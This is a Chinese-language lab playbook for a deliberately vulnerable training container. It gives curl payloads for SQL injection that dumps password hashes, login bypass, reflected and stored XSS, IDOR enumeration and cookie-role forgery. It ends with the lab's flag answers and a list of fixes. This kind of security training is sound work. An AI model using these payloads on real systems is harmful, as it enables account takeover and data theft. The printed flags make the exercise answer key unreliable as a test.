# Playbook 01：Web 注入（SQLi / XSS）

目標：`http://vuln-web:5000`（容器內）或 `http://127.0.0.1:8080`（主機）
授權範圍：本 lab 的 vuln-web 容器。

## 1. SQL injection（搜尋）

```bash
curl -s 'http://127.0.0.1:8080/search?q=Laptop'
# 破口：單引號
curl -s "http://127.0.0.1:8080/search?q='"
# UNION 撈 users（products 有 4 欄：id,name,price,description）
curl -s "http://127.0.0.1:8080/search?q=' UNION SELECT id,username,0,password_hash FROM users-- -"
```

用 labkit：

```bash
labkit sqli http://127.0.0.1:8080/search q
```

## 2. 登入繞過

```bash
curl -s -X POST http://127.0.0.1:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin'\''-- ","password":"x"}'
```

## 3. 反射型 XSS

```bash
curl -s 'http://127.0.0.1:8080/greet?name=<script>alert(1)</script>'
# 瀏覽器開：http://127.0.0.1:8080/greet?name=<script>alert(document.cookie)</script>
```

## 4. 儲存型 XSS

在 `http://127.0.0.1:8080/comments` 貼上 `<script>alert(1)</script>`，重新整理即觸發。

## 5. IDOR 拿 admin 的 private note

```bash
labkit idor 'http://127.0.0.1:8080/note/{id}' 1 5
curl -s http://127.0.0.1:8080/note/2      # FLAG{id_the_data_leak_is_easy}
```

## 取得 flag

- `note/2` → `FLAG{id_the_data_leak_is_easy}`
- `/admin`（偽造 cookie `session_role=admin`）→ `FLAG{you_are_admin_via_cookie_forgery}`

## 修補

- 參數化查詢（rusqlite `?1` / mysql `?`）。
- 輸出轉義（HTML entity），內容安全政策 CSP。
- 物件層授權：每次存取 note 檢查 `owner == session_user`。
- 伺服器端 session，不要信 cookie 內的角色。
